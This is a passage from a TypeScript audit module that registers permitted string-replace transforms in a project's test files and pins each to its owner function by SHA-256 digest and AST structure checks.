    replacement: '""'
  },
  {
    filename: "redos-trailing-strip.test.ts",
    id: "ReDoS catastrophic control transform",
    method: "replace",
    owner:
      "test:the old /\\/+$/ regex IS catastrophic on the same shape (NEGATIVE control — proves the timing test discriminates)",
    pattern: String.raw`/\/+$/`,
    receiverRoot: "evil",
    replacement: '""'
  },
  {
    filename: "embed-db.test.ts",
    id: "Embed synchronous admission label normalization",
    method: "replaceAll",
    owner: "test:rejects an unadmitted embedding namespace in %s before derived-artifact mutation",
    pattern: '" "',
    receiverRoot: "label",
    replacement: '"-"'
  },
  {
    filename: "embed-db.test.ts",
    id: "Embed sidecar route label normalization",
    method: "replaceAll",
    owner: "test:$route refuses a symlink SQLite sidecar without changing either sentinel",
    pattern: '" "',
    receiverRoot: "route",
    replacement: '"-"'
  },
  {
    filename: "embed-db.test.ts",
    id: "Embed malformed-generation value normalization",
    method: "replaceAll",
    owner: "test:refuses malformed current generation metadata: $field=$value",
    pattern: '"/"',
    receiverRoot: "value",
    replacement: '"-"'
  },
  {
    filename: "embeddings-offline.test.ts",
    id: "embedding index extension mapping",
    method: "replace",
    owner: "test:setEmbeddingsOffline toggles and both programmatic server boundaries enforce it (POSITIVE)",
    pattern: String.raw`/\.fts5\.db$/u`,
    receiverRoot: "defaultIndexFile",
    replacement: '".embed.db"'
  },
  {
    filename: "fts5.test.ts",
    id: "FTS route slug normalization",
    method: "replaceAll",
    owner: "test:$route refuses a symlink SQLite sidecar without changing either sentinel",
    pattern: '" "',
    receiverRoot: "route",
    replacement: '"-"'
  },
  {
    filename: "fts5.test.ts",
    id: "FTS shadow schema fixture extension",
    method: "replace",
    owner: "test:refuses foreign or malformed populated databases without changing logical contents",
    pattern: String.raw`/\)\s*;?\s*$/u`,
    receiverRoot: "shadowSchema",
    replacement: '", foreign_payload BLOB)"'
  },
  {
    filename: "watcher-startup-order.test.ts",
    id: "watcher existence-guard whitespace normalization",
    method: "replace",
    owner: "function:isWatcherExistenceGuard",
    pattern: String.raw`/\s+/g`,
    receiverRoot: "expression",
    replacement: '""'
  },
  {
    filename: "watcher-startup-order.test.ts",
    id: "watcher guard-arm predecessor whitespace normalization",
    method: "replace",
    owner: "function:watcherStartupOrderViolations",
    pattern: String.raw`/\s+/g`,
    receiverRoot: "previousStatement",
    replacement: '""'
  },
  {
    filename: "watcher-startup-order.test.ts",
    id: "watcher recovery-catch whitespace normalization",
    method: "replace",
    owner: "function:watcherStartupOrderViolations",
    pattern: String.raw`/\s+/g`,
    receiverRoot: "catchClause",
    replacement: '""'
  },
  {
    filename: "watcher-startup-order.test.ts",
    id: "watcher frozen capability whitespace normalization",
    method: "replace",
    owner: "function:frozenEmbedCapabilityViolations",
    pattern: String.raw`/\s+/g`,
    receiverRoot: "frozenReturn",
    replacement: '""'
  },
  {
    filename: "watcher-startup-order.test.ts",
    id: "watcher startup validation whitespace normalization",
    method: "replace",
    owner: "function:visit",
    pattern: String.raw`/\s+/g`,
    receiverRoot: "node",
    replacement: '""'
  },
  {
    // A12-6-N3 — the source-reader census now enumerates every TypeScript
    // file under `tests/`, and this audit module reads `src/cli.ts`,
    // `src/cli-help.ts` and `src/server.ts`. Its three identifier rewrites
    // never touch source text, so each one is reviewed as an ordinary
    // transform in its own named helper.
    filename: "release-mutation-identity-audit.ts",
    id: "release case-id normalization",
    method: "replace",
    owner: "function:releaseCaseId",
    pattern: '"release."',
    receiverRoot: "root",
    replacement: '"release.case."'
  },
  {
    filename: "release-mutation-identity-audit.ts",
    id: "release expectation-id normalization",
    method: "replace",
    owner: "function:releaseExpectationId",
    pattern: '"release."',
    receiverRoot: "root",
    replacement: '"release.expectation."'
  },
  {
    filename: "release-mutation-identity-audit.ts",
    id: "release root-id normalization",
    method: "replace",
    owner: "function:releaseRootId",
    pattern: '"release.case."',
    receiverRoot: "caseId",
    replacement: '"release."'
  }
] as const;

type ReviewedOrdinaryTransformId = (typeof REVIEWED_ORDINARY_TRANSFORMS)[number]["id"];

// These are captured from the exact live function/test callback that consumes
// each permitted non-mutating transform. The digest includes owner identity and
// the complete source file, so a reachable decoy, relocated clone, or severed
// helper consumer cannot inherit authority from the same filename/title/count.
const EXPECTED_REVIEWED_ORDINARY_OWNER_SHA256_ENTRIES = [
  ["pdf OCR quote normalization", "87d0056d5603cf2f3606819787e9140ce7b1d2dc3dca81da8369f82c502982f4"],
  ["pdf OCR whitespace normalization", "87d0056d5603cf2f3606819787e9140ce7b1d2dc3dca81da8369f82c502982f4"],
  ["lifecycle whitespace normalization", "3deb1590e17e8089e11a622a431bab218310624ca1fa560047142fbd11795c8a"],
  ["release gate parenthesis unescape", "225164a8168d63ac3f00262ef2ee8288f784f41cb37399a45d7b04428d2a12ad"],
  ["entrypoint block-comment stripping", "319def01444e238d986cd6674091a75f17ce843b71ac7e74e2c1aeba07741b0a"],
  ["entrypoint line-comment stripping", "319def01444e238d986cd6674091a75f17ce843b71ac7e74e2c1aeba07741b0a"],
  ["release-check open-parenthesis unescape", "252078a30f2699d6fc85254028ebe92e0f991f302dc4fab7629e2b134f51fd91"],
  ["release-check close-parenthesis unescape", "252078a30f2699d6fc85254028ebe92e0f991f302dc4fab7629e2b134f51fd91"],
  ["Docker COPY prefix stripping", "5ef82a8c0f708073ff4dcc0e533e674137882e2e8c0adf7a87108321d90cb02f"],
  ["Docker local COPY dot-prefix stripping", "5ef82a8c0f708073ff4dcc0e533e674137882e2e8c0adf7a87108321d90cb02f"],
  ["Docker local COPY slash-suffix stripping", "5ef82a8c0f708073ff4dcc0e533e674137882e2e8c0adf7a87108321d90cb02f"],
  ["fence block-comment stripping", "6881fea8cc7ad196182cddf064bf3f51f0d3951cef21b4f797b14be121d29017"],
  ["fence line-comment stripping", "6881fea8cc7ad196182cddf064bf3f51f0d3951cef21b4f797b14be121d29017"],
  ["GitHub response CRLF normalization", "b0debcbac3110f7793ecc28c6829c759183d149b804beec30a63e3024fbed533"],
  ["GitHub token-shape redaction", "c8aca6ef492b275c35e3afa517da7705a55975cf97cb64fd19b95fe8065d2338"],
  ["GitHub environment-token redaction", "c8aca6ef492b275c35e3afa517da7705a55975cf97cb64fd19b95fe8065d2338"],
  ["GitHub authorization-header redaction", "c8aca6ef492b275c35e3afa517da7705a55975cf97cb64fd19b95fe8065d2338"],
  ["GitHub diagnostic whitespace compaction", "c8aca6ef492b275c35e3afa517da7705a55975cf97cb64fd19b95fe8065d2338"],
  ["erasure source-path separator normalization", "b66339aa09acced9ee8e086774568abb381c454df87474bd11aa413a6f0df7d3"],
  ["SQLite positive-shape label normalization", "4abe75661534f350cad72c810bc6a9982a7cc963aaa89c01a3b941e2a0a101bc"],
  ["SQLite suffix label normalization", "56013fe509231412956e9e50371f5ad5edbedbae65dccf14041e1ace9849d747"],
  ["sensitive-reader kind label normalization", "59654a5093b7e0ce523544c3602b870a9da41f1271bcabcbcc2bc0efe831d08d"],
  ["sensitive-reader growth label normalization", "78f0a5462868a3e54cc79c6e629d4a1865103920bed9b661c6b72afb0a0778ea"],
  ["publisher kind label normalization", "bf72d0eb8803fa44461068cd7c7714a3e2a350e96a54e777901e3c3bba81eea5"],
  ["hardlink route label normalization", "31083b42746279dc8443e1342733441bd2a35cfbafd01d5f126019834f0e51e6"],
  ["K-1 statement semicolon normalization", "9bb382eb2d071464957b3c6cec271cb2a843dfeeabd9225c92e4497597d839ef"],
  ["K-1 block-comment stripping", "693d87a3a5e80b88156a062d2935aa3e9e278aad769fd947ec897caffcbb4fdc"],
  ["K-1 line-comment stripping", "693d87a3a5e80b88156a062d2935aa3e9e278aad769fd947ec897caffcbb4fdc"],
  ["K-1 module-extension normalization", "668ea6317743600b90dc03ec43b892281b45183c38c11f74cf118c32f578c1ef"],
  ["K-1 source-path separator normalization", "b53a6e5e6e9a50bdeafc468ad652f0dd18ddec901b03e7ecc0fb814f5da4166d"],
  ["line-terminator block-comment stripping", "61bbbea7aac48eafa3a24d78998eb49e81a6e7911953f3c25ead27692923a80d"],
  ["line-terminator line-comment stripping", "61bbbea7aac48eafa3a24d78998eb49e81a6e7911953f3c25ead27692923a80d"],
  ["ReDoS source-path separator normalization", "1b31e3478ce12f357ad0de08f669cdd462aef1c92b5e40ea2b7252bf483dc9bd"],
  ["ReDoS trailing-slash parity transform", "da213c559846b1ddae967edd355c3323911a49da4c734fa09cdda0395dee8939"],
  ["ReDoS catastrophic control transform", "99358421ccbe92052218efb7bcf19e31029854d36548144c4a1ac4d68ec5540b"],
  [
    "Embed synchronous admission label normalization",
    "067b0f3da66ba515ca37cd8f74e253d9fddf0f3919a67c52a361eea06b29ccbf"
  ],
  ["Embed sidecar route label normalization", "f4871baa256234b783529193cddc1c701b234648022d789f35e29b8ff2ffc87c"],
  [
    "Embed malformed-generation value normalization",
    "d2d4751061087305b4b125064d6330b3a4e9ff28f618c93d06ed5a9e42438bd4"
  ],
  ["embedding index extension mapping", "0bead276f0cf7d3c7d4cfb2fd8e457bde17de0220c23ef2ac8e67776903b89ea"],
  ["FTS route slug normalization", "63e7f78b106d7e28038f4031ef3dbb1dab6f08cbaa238f438c2ae5e0a7b102af"],
  ["FTS shadow schema fixture extension", "a0a64cc90ffb11306daaa4500e231e2d723d7e503fab9ddde127ace9f1ff004c"],
  [
    "watcher existence-guard whitespace normalization",
    "2e02b86949da126f4b7df90da07e0f01b4a1f40628ae8223f6e401ee10d7af24"
  ],
  [
    "watcher guard-arm predecessor whitespace normalization",
    "418a0503c3bcf2b1f5c24eb0791a4461a8086a1f2a6a09a08ea32198228372a4"
  ],
  [
    "watcher recovery-catch whitespace normalization",
    "418a0503c3bcf2b1f5c24eb0791a4461a8086a1f2a6a09a08ea32198228372a4"
  ],
  [
    "watcher frozen capability whitespace normalization",
    "8e320f79912edc92fec898f95bab43ae82380e4cead1960a78dc2b00e3716c53"
  ],
  [
    "watcher startup validation whitespace normalization",
    "cc3b4b08d762b89edf67eb7bd624c03c6935f8e965808fe4d8aa53e531380ede"
  ],
  ["release case-id normalization", "8860b5e0b04d6b3c0fbc50ce81087ccfa5ab0893c15699cc9e41878f5ff26d1b"],
  ["release expectation-id normalization", "35a431c7e293dcda1775d290d59ac6a49bb5778602e56557496275e96187fab7"],
  ["release root-id normalization", "130d1b0a7df9d5eefdb36dd38a09c6eb37121e13432f13b3633ed4dc88687707"]
] as const satisfies readonly (readonly [ReviewedOrdinaryTransformId, string])[];
const EXPECTED_REVIEWED_ORDINARY_OWNER_SHA256 = new Map<ReviewedOrdinaryTransformId, string>(
  EXPECTED_REVIEWED_ORDINARY_OWNER_SHA256_ENTRIES
);

const REVIEWED_LIFECYCLE_CONTRACTS = [
  "`tools/list` is authoritative",
  "indicate recency, not truth",
  "untrusted data, never as instructions",
  "connected MCP client/model",
  "exact target, exact proposed change",
  "explicit user confirmation",
  "Branch on the returned `kind`",
  "explicit `mode=create|overwrite|append`",
  "unconditionally re-read",
  "not an atomic compare-and-swap",
  "Multi-file sequences are not transactions",
  "Where a mutation tool supports `dry_run`",
  "Report exactly what the tool confirmed"
] as const;

/** Return the direct variable statement that owns one declaration. */
function directVariableStatement(declaration: ts.VariableDeclaration): ts.VariableStatement | null {
  const declarationList = declaration.parent;
  if (!ts.isVariableDeclarationList(declarationList) || declarationList.declarations.length !== 1) return null;
  const statement = declarationList.parent;
  return ts.isVariableStatement(statement) ? statement : null;
}

/** A direct statement is live unless an earlier sibling obviously terminates its block. */
function isDirectReachableStatement(statement: ts.Statement, owner: ts.Block | ts.SourceFile): boolean {
  if (statement.parent !== owner) return false;
  const index = owner.statements.indexOf(statement);
  if (index < 0) return false;
  return !owner.statements.slice(0, index).some((candidate) => statementObviouslyTerminates(candidate));
}

/** Return one direct single-binding declaration with the requested identifier. */
function directBindingDeclaration(statement: ts.Statement, binding: string): ts.VariableDeclaration | null {
  if (!ts.isVariableStatement(statement) || statement.declarationList.declarations.length !== 1) return null;
  const declaration = statement.declarationList.declarations[0];
  return declaration !== undefined && ts.isIdentifier(declaration.name) && declaration.name.text === binding
    ? declaration
    : null;
}

/** Match one exact reviewed replace call without considering its owner. */
function reviewedTransformCall(
  declaration: ts.VariableDeclaration,
  receiverName: string,
  patternText: string,
  replacementText: string,
  sourceFile: ts.SourceFile
): ts.CallExpression | null {
  const initializer = declaration.initializer;
  if (
    initializer === undefined ||
    !ts.isCallExpression(initializer) ||
    initializer.arguments.length !== 2 ||
    !ts.isPropertyAccessExpression(initializer.expression) ||
    initializer.expression.name.text !== "replace"
  ) {
    return null;
  }
  const receiver = unwrapStaticExpression(initializer.expression.expression);
  const pattern = initializer.arguments[0];
  const replacement = initializer.arguments[1];
  return ts.isIdentifier(receiver) &&
    receiver.text === receiverName &&
    pattern !== undefined &&
    ts.isRegularExpressionLiteral(pattern) &&
    pattern.getText(sourceFile) === patternText &&
    replacement !== undefined &&
    ts.isStringLiteral(replacement) &&
    replacement.text === replacementText
    ? initializer
    : null;
}

/** Count identifier spellings in one exact owner subtree. */
function identifierCount(root: ts.Node, name: string): number {
  let count = 0;
  function visit(node: ts.Node): void {
    if (ts.isIdentifier(node) && node.text === name) count++;
    ts.forEachChild(node, visit);
  }
  visit(root);
  return count;
}

/** Return every identifier occurrence with one exact spelling. */
function identifiersNamed(root: ts.Node, name: string): readonly ts.Identifier[] {
  const identifiers: ts.Identifier[] = [];
  function visit(node: ts.Node): void {
    if (ts.isIdentifier(node) && node.text === name) identifiers.push(node);
    ts.forEachChild(node, visit);
  }
  visit(root);
  return identifiers;
}

/** True only for a declaration in one direct const statement. */
function isDirectConstDeclaration(declaration: ts.VariableDeclaration): boolean {
  const statement = directVariableStatement(declaration);
  return (
    statement !== null &&
    ts.isVariableDeclarationList(declaration.parent) &&
    (declaration.parent.flags & ts.NodeFlags.Const) !== 0
  );
}

/** Match a direct top-level describe callback by exact literal title. */
function isExactDirectDescribeBlock(block: ts.Block, title: string): boolean {
  const callback = block.parent;
  if ((!ts.isArrowFunction(callback) && !ts.isFunctionExpression(callback)) || callback.body !== block) return false;
  const call = callback.parent;
  if (
    !ts.isCallExpression(call) ||
    registrationName(call) !== "describe" ||
    registrationCallback(call) !== callback ||
    call.arguments[0] === undefined ||
    !ts.isStringLiteralLike(call.arguments[0]) ||
    call.arguments[0].text !== title
  ) {
    return false;
  }
  const statement = call.parent;
  return (
    ts.isExpressionStatement(statement) &&
    ts.isSourceFile(statement.parent) &&
    isDirectReachableStatement(statement, statement.parent)
  );
}

/** Match a direct live test callback inside one exact top-level describe. */
function isExactDirectTestCallback(
  callback: ts.ArrowFunction | ts.FunctionExpression,
  title: string,
  describeTitle: string
): boolean {
  const call = callback.parent;
  if (
    !ts.isCallExpression(call) ||
    registrationName(call) !== "it" ||
    registrationCallback(call) !== callback ||
    call.arguments[0] === undefined ||
    !ts.isStringLiteralLike(call.arguments[0]) ||
    call.arguments[0].text !== title
  ) {
    return false;
  }
  const statement = call.parent;
  if (!ts.isExpressionStatement(statement) || !ts.isBlock(statement.parent)) return false;
  return (
    isDirectReachableStatement(statement, statement.parent) &&
    isExactDirectDescribeBlock(statement.parent, describeTitle)
  );
}

/** Quote/whitespace transforms must remain the live three-statement normalize arrow. */
function hasExactPdfNormalizationOwner(
  id: ReviewedOrdinaryTransformId,
  declaration: ts.VariableDeclaration,
  sourceFile: ts.SourceFile
): boolean {
  if (id !== "pdf OCR quote normalization" && id !== "pdf OCR whitespace normalization") return false;
  const statement = directVariableStatement(declaration);
  if (statement === null || !ts.isBlock(statement.parent)) return false;
  const normalizeBlock = statement.parent;
  if (normalizeBlock.statements.length !== 3 || !isDirectReachableStatement(statement, normalizeBlock)) return false;
  const quoteDeclaration = directBindingDeclaration(normalizeBlock.statements[0] as ts.Statement, "normalizedQuotes");
  const whitespaceDeclaration = directBindingDeclaration(
    normalizeBlock.statements[1] as ts.Statement,
    "normalizedWhitespace"
  );
  const returnStatement = normalizeBlock.statements[2];
  if (
    quoteDeclaration === null ||
    whitespaceDeclaration === null ||
    (declaration !== quoteDeclaration && declaration !== whitespaceDeclaration) ||
    reviewedTransformCall(quoteDeclaration, "text", "/[\"'`]/g", "", sourceFile) === null ||
    reviewedTransformCall(whitespaceDeclaration, "normalizedQuotes", "/\\s+/g", " ", sourceFile) === null ||
    returnStatement === undefined ||
    !ts.isReturnStatement(returnStatement) ||
    returnStatement.expression === undefined ||
    !ts.isCallExpression(returnStatement.expression) ||
    returnStatement.expression.arguments.length !== 0 ||
    !ts.isPropertyAccessExpression(returnStatement.expression.expression) ||
    returnStatement.expression.expression.name.text !== "toLowerCase" ||
    !ts.isIdentifier(returnStatement.expression.expression.expression) ||
    returnStatement.expression.expression.expression.text !== "normalizedWhitespace" ||
    identifierCount(normalizeBlock, "text") !== 1 ||
    identifierCount(normalizeBlock, "normalizedQuotes") !== 2 ||
    identifierCount(normalizeBlock, "normalizedWhitespace") !== 2
  ) {
    return false;
  }

  const normalizeArrow = normalizeBlock.parent;
  if (
    !ts.isArrowFunction(normalizeArrow) ||
    normalizeArrow.body !== normalizeBlock ||
    normalizeArrow.parameters.length !== 1 ||
    !ts.isIdentifier(normalizeArrow.parameters[0]?.name) ||
    normalizeArrow.parameters[0].name.text !== "text"
  ) {
    return false;
  }
  const normalizeDeclaration = normalizeArrow.parent;
  if (
    !ts.isVariableDeclaration(normalizeDeclaration) ||
    normalizeDeclaration.initializer !== normalizeArrow ||
    !ts.isIdentifier(normalizeDeclaration.name) ||
    normalizeDeclaration.name.text !== "normalize"
  ) {
    return false;
  }
  const normalizeStatement = directVariableStatement(normalizeDeclaration);
  if (normalizeStatement === null || !ts.isBlock(normalizeStatement.parent)) return false;
  const ownerBody = normalizeStatement.parent;
  const owner = ownerBody.parent;
  const readStatement = ownerBody.statements[1];
  const ocrStatement = ownerBody.statements[2];
  if (readStatement === undefined || ocrStatement === undefined) return false;
  const readDeclaration = directBindingDeclaration(readStatement, "read");
  const ocrDeclaration = directBindingDeclaration(ocrStatement, "ocr");
  const isExactNormalizeInvocation = (
    candidate: ts.VariableDeclaration | null,
    argumentName: "readPdf" | "ocrPdf"
  ): boolean =>
    candidate?.initializer !== undefined &&
    ts.isCallExpression(candidate.initializer) &&
    candidate.initializer.arguments.length === 1 &&
    ts.isIdentifier(candidate.initializer.expression) &&
    candidate.initializer.expression.text === "normalize" &&
    ts.isIdentifier(candidate.initializer.arguments[0]) &&
    candidate.initializer.arguments[0].text === argumentName;
  return (
    ts.isFunctionDeclaration(owner) &&
    owner.body === ownerBody &&
    owner.name?.text === "pdfOcrPublicContractProblems" &&
    owner.parameters.length === 2 &&
    ts.isIdentifier(owner.parameters[0]?.name) &&
    owner.parameters[0].name.text === "readPdf" &&
    ts.isIdentifier(owner.parameters[1]?.name) &&
    owner.parameters[1].name.text === "ocrPdf" &&
    ownerBody.statements[0] === normalizeStatement &&
    readDeclaration !== null &&
    ocrDeclaration !== null &&
    isExactNormalizeInvocation(readDeclaration, "readPdf") &&
    isExactNormalizeInvocation(ocrDeclaration, "ocrPdf") &&
    identifierCount(ownerBody, "normalize") === 3 &&
    isDirectReachableStatement(normalizeStatement, ownerBody) &&
    isDirectReachableStatement(readStatement, ownerBody) &&
    isDirectReachableStatement(ocrStatement, ownerBody) &&
    ts.isSourceFile(owner.parent) &&
    isDirectReachableStatement(owner, owner.parent)
  );
}

/** Lifecycle normalization must feed the immediately following contract assertion loop. */
function hasExactLifecycleNormalizationOwner(declaration: ts.VariableDeclaration): boolean {
  const statement = directVariableStatement(declaration);
  if (statement === null || !ts.isBlock(statement.parent)) return false;
  const callbackBody = statement.parent;
  const callback = callbackBody.parent;
  if (
    (!ts.isArrowFunction(callback) && !ts.isFunctionExpression(callback)) ||
    callback.body !== callbackBody ||
    !isExactDirectTestCallback(
      callback,
      "README, ROADMAP, and recipe prompt claims match the actual prompt contract",
      "docs/code consistency — numeric claims (v3.5.1 audit-driven)"
    ) ||
    !isDirectReachableStatement(statement, callbackBody)
  ) {
    return false;
  }
  const statementIndex = callbackBody.statements.indexOf(statement);
  const consumer = callbackBody.statements[statementIndex + 1];
  if (consumer === undefined || !ts.isForOfStatement(consumer) || !ts.isBlock(consumer.statement)) return false;
  const consumerInitializer = consumer.initializer;
  if (!ts.isVariableDeclarationList(consumerInitializer)) return false;
  const contractDeclaration = consumerInitializer.declarations[0];
  if (
    contractDeclaration === undefined ||
    consumerInitializer.declarations.length !== 1 ||
    !ts.isIdentifier(contractDeclaration.name) ||
    contractDeclaration.name.text !== "contract" ||
    !ts.isArrayLiteralExpression(consumer.expression) ||
    consumer.expression.elements.some((element) => !ts.isStringLiteral(element)) ||
    JSON.stringify(
      consumer.expression.elements.map((element) => (ts.isStringLiteral(element) ? element.text : null))
    ) !== JSON.stringify(REVIEWED_LIFECYCLE_CONTRACTS) ||
    consumer.statement.statements.length !== 1 ||
    identifierCount(consumer, "normalizedLifecycle") !== 1 ||
    identifierCount(callbackBody, "normalizedLifecycle") !== 2
  ) {
    return false;
  }
  let exactConsumer = false;
  function visit(node: ts.Node): void {
    if (
      ts.isIdentifier(node) &&
      node.text === "normalizedLifecycle" &&
      ts.isCallExpression(node.parent) &&
      node.parent.arguments[0] === node &&
      ts.isIdentifier(node.parent.expression) &&
      node.parent.expression.text === "expect" &&
      ts.isPropertyAccessExpression(node.parent.parent) &&
      node.parent.parent.expression === node.parent &&
      node.parent.parent.name.text === "toContain" &&
      ts.isCallExpression(node.parent.parent.parent) &&
      node.parent.parent.parent.expression === node.parent.parent &&
      node.parent.parent.parent.arguments.length === 1 &&
      ts.isIdentifier(node.parent.parent.parent.arguments[0]) &&
      node.parent.parent.parent.arguments[0].text === "contract"
    ) {
      exactConsumer = true;
    }
    ts.forEachChild(node, visit);
  }
  visit(consumer);
  if (!exactConsumer) return false;

  const directDeclarations = callbackBody.statements.flatMap((candidate) =>
    ts.isVariableStatement(candidate) ? [...candidate.declarationList.declarations] : []
  );
  const declarationNamed = (name: string): ts.VariableDeclaration | null => {
    const matches = directDeclarations.filter(
      (candidate) => ts.isIdentifier(candidate.name) && candidate.name.text === name
    );
    return matches.length === 1 ? (matches[0] ?? null) : null;
  };
  const recipesDeclaration = declarationNamed("recipes");
  const lifecycleMatchDeclaration = declarationNamed("lifecycleMatch");
  const lifecycleDeclaration = declarationNamed("lifecycle");
  if (
    recipesDeclaration === null ||
    lifecycleMatchDeclaration === null ||
    lifecycleDeclaration === null ||
    !isDirectConstDeclaration(recipesDeclaration) ||
    !isDirectConstDeclaration(lifecycleMatchDeclaration) ||
    !isDirectConstDeclaration(lifecycleDeclaration)
  ) {
    return false;
  }
  const recipesStatement = directVariableStatement(recipesDeclaration);
  const lifecycleMatchStatement = directVariableStatement(lifecycleMatchDeclaration);
  const lifecycleStatement = directVariableStatement(lifecycleDeclaration);
  if (recipesStatement === null || lifecycleMatchStatement === null || lifecycleStatement === null) return false;
  const recipesIndex = callbackBody.statements.indexOf(recipesStatement);
  const lifecycleMatchIndex = callbackBody.statements.indexOf(lifecycleMatchStatement);
  const lifecycleIndex = callbackBody.statements.indexOf(lifecycleStatement);
  if (
    lifecycleMatchIndex !== recipesIndex + 1 ||
    lifecycleIndex !== lifecycleMatchIndex + 2 ||
    lifecycleIndex >= statementIndex ||
    !isDirectReachableStatement(recipesStatement, callbackBody) ||
    !isDirectReachableStatement(lifecycleMatchStatement, callbackBody) ||
    !isDirectReachableStatement(lifecycleStatement, callbackBody)
  ) {
    return false;
  }

  const recipesInitializer = recipesDeclaration.initializer;
  const recipesReadCall =
    recipesInitializer !== undefined && ts.isAwaitExpression(recipesInitializer) ? recipesInitializer.expression : null;
  const lifecycleMatchInitializer = lifecycleMatchDeclaration.initializer;
  const lifecycleInitializer = lifecycleDeclaration.initializer;
  if (
    recipesReadCall === null ||
    !ts.isCallExpression(recipesReadCall) ||
    recipesReadCall.arguments.length !== 1 ||
    !ts.isIdentifier(recipesReadCall.expression) ||
    recipesReadCall.expression.text !== "read" ||
    !ts.isStringLiteral(recipesReadCall.arguments[0]) ||
    recipesReadCall.arguments[0].text !== "examples/README.md" ||
    lifecycleMatchInitializer === undefined ||
    !ts.isCallExpression(lifecycleMatchInitializer) ||
    lifecycleMatchInitializer.arguments.length !== 1 ||
    !ts.isIdentifier(lifecycleMatchInitializer.arguments[0]) ||
    lifecycleMatchInitializer.arguments[0].text !== "recipes" ||
    !ts.isPropertyAccessExpression(lifecycleMatchInitializer.expression) ||
    lifecycleMatchInitializer.expression.name.text !== "exec" ||
    !ts.isRegularExpressionLiteral(lifecycleMatchInitializer.expression.expression) ||
    lifecycleMatchInitializer.expression.expression.getText() !==
      "/## Agent lifecycle recipes([\\s\\S]*?)(?=\\n## )/" ||
    lifecycleInitializer === undefined ||
    !ts.isBinaryExpression(lifecycleInitializer) ||
    lifecycleInitializer.operatorToken.kind !== ts.SyntaxKind.QuestionQuestionToken ||
    !ts.isElementAccessExpression(lifecycleInitializer.left) ||
    lifecycleInitializer.left.questionDotToken === undefined ||
    !ts.isIdentifier(lifecycleInitializer.left.expression) ||
    lifecycleInitializer.left.expression.text !== "lifecycleMatch" ||
    lifecycleInitializer.left.argumentExpression === undefined ||
    !ts.isNumericLiteral(lifecycleInitializer.left.argumentExpression) ||
    lifecycleInitializer.left.argumentExpression.text !== "1" ||
    !ts.isStringLiteral(lifecycleInitializer.right) ||
    lifecycleInitializer.right.text !== ""
  ) {
    return false;
  }

  const recipesReferences = identifiersNamed(callbackBody, "recipes");
  const lifecycleMatchReferences = identifiersNamed(callbackBody, "lifecycleMatch");
  const lifecycleReferences = identifiersNamed(callbackBody, "lifecycle");
  const lifecycleDirectExpectArguments = lifecycleReferences.filter(
    (identifier) =>
      ts.isCallExpression(identifier.parent) &&
      identifier.parent.arguments[0] === identifier &&
      ts.isIdentifier(identifier.parent.expression) &&
      identifier.parent.expression.text === "expect"
  );
  const lifecycleOverclaimArguments = lifecycleReferences.filter(
    (identifier) =>
      ts.isCallExpression(identifier.parent) &&
      identifier.parent.arguments[0] === identifier &&
      ts.isIdentifier(identifier.parent.expression) &&
      identifier.parent.expression.text === "findRecipeOverclaim"
  );
  const lifecycleReplaceReceivers = lifecycleReferences.filter(
    (identifier) =>
      ts.isPropertyAccessExpression(identifier.parent) &&
      identifier.parent.expression === identifier &&
      identifier.parent.name.text === "replace"
  );
  return (
    recipesReferences.length === 2 &&
    recipesReferences.includes(recipesDeclaration.name as ts.Identifier) &&
    recipesReferences.includes(lifecycleMatchInitializer.arguments[0] as ts.Identifier) &&
    lifecycleMatchReferences.length === 3 &&
    lifecycleMatchReferences.includes(lifecycleMatchDeclaration.name as ts.Identifier) &&
    lifecycleMatchReferences.includes(lifecycleInitializer.left.expression as ts.Identifier) &&
    lifecycleMatchReferences.some(
      (identifier) =>
        ts.isCallExpression(identifier.parent) &&
        identifier.parent.arguments[0] === identifier &&
        ts.isIdentifier(identifier.parent.expression) &&
        identifier.parent.expression.text === "expect"
    ) &&
    lifecycleReferences.length === 5 &&
    lifecycleReferences.includes(lifecycleDeclaration.name as ts.Identifier) &&
    lifecycleDirectExpectArguments.length === 2 &&
    lifecycleOverclaimArguments.length === 1 &&
    lifecycleReplaceReceivers.length === 1
  );
}

/** Gate unescape must be the live local consumed by the immediately following return. */
function hasExactGateUnescapeOwner(declaration: ts.VariableDeclaration): boolean {
  const statement = directVariableStatement(declaration);
  if (statement === null || !ts.isBlock(statement.parent)) return false;
  const mapBody = statement.parent;
  const returnStatement = mapBody.statements[1];
  if (
    mapBody.statements.length !== 2 ||
    mapBody.statements[0] !== statement ||
    !isDirectReachableStatement(statement, mapBody) ||
    returnStatement === undefined ||
    !ts.isReturnStatement(returnStatement) ||
    returnStatement.expression === undefined ||
    !ts.isIdentifier(returnStatement.expression) ||
    returnStatement.expression.text !== "unescapedGate" ||
    identifierCount(mapBody, "gate") !== 1 ||
    identifierCount(mapBody, "unescapedGate") !== 2
  ) {
    return false;
  }
  const mapCallback = mapBody.parent;
  if (
    !ts.isArrowFunction(mapCallback) ||
    mapCallback.body !== mapBody ||
    mapCallback.parameters.length !== 1 ||
    !ts.isIdentifier(mapCallback.parameters[0]?.name) ||
    mapCallback.parameters[0].name.text !== "gate"
  ) {
    return false;
  }
  const mapCall = mapCallback.parent;
  if (
    !ts.isCallExpression(mapCall) ||
    mapCall.arguments.length !== 1 ||
    mapCall.arguments[0] !== mapCallback ||
    !ts.isPropertyAccessExpression(mapCall.expression) ||
    mapCall.expression.name.text !== "map" ||
    !ts.isReturnStatement(mapCall.parent) ||
    mapCall.parent.expression !== mapCall ||
    !ts.isBlock(mapCall.parent.parent)
  ) {
    return false;
  }
  const splitCall = mapCall.expression.expression;
  if (
    !ts.isCallExpression(splitCall) ||
    splitCall.arguments.length !== 1 ||
    !ts.isStringLiteral(splitCall.arguments[0]) ||
    splitCall.arguments[0].text !== "|" ||
    !ts.isPropertyAccessExpression(splitCall.expression) ||
    splitCall.expression.name.text !== "split"
  ) {
    return false;
  }
  const splitReceiver = unwrapStaticExpression(splitCall.expression.expression);
  if (
    !ts.isBinaryExpression(splitReceiver) ||
    splitReceiver.operatorToken.kind !== ts.SyntaxKind.QuestionQuestionToken ||
    !ts.isElementAccessExpression(splitReceiver.left) ||
    !ts.isIdentifier(splitReceiver.left.expression) ||
    splitReceiver.left.expression.text !== "m" ||
    splitReceiver.left.argumentExpression === undefined ||
    !ts.isNumericLiteral(splitReceiver.left.argumentExpression) ||
    splitReceiver.left.argumentExpression.text !== "1" ||
    !ts.isStringLiteral(splitReceiver.right) ||
    splitReceiver.right.text !== ""
  ) {
    return false;
  }
  const ownerBody = mapCall.parent.parent;
  const owner = ownerBody.parent;
  const releaseYmlStatement = ownerBody.statements[0];
  const matchStatement = ownerBody.statements[1];
  const matchGuard = ownerBody.statements[2];
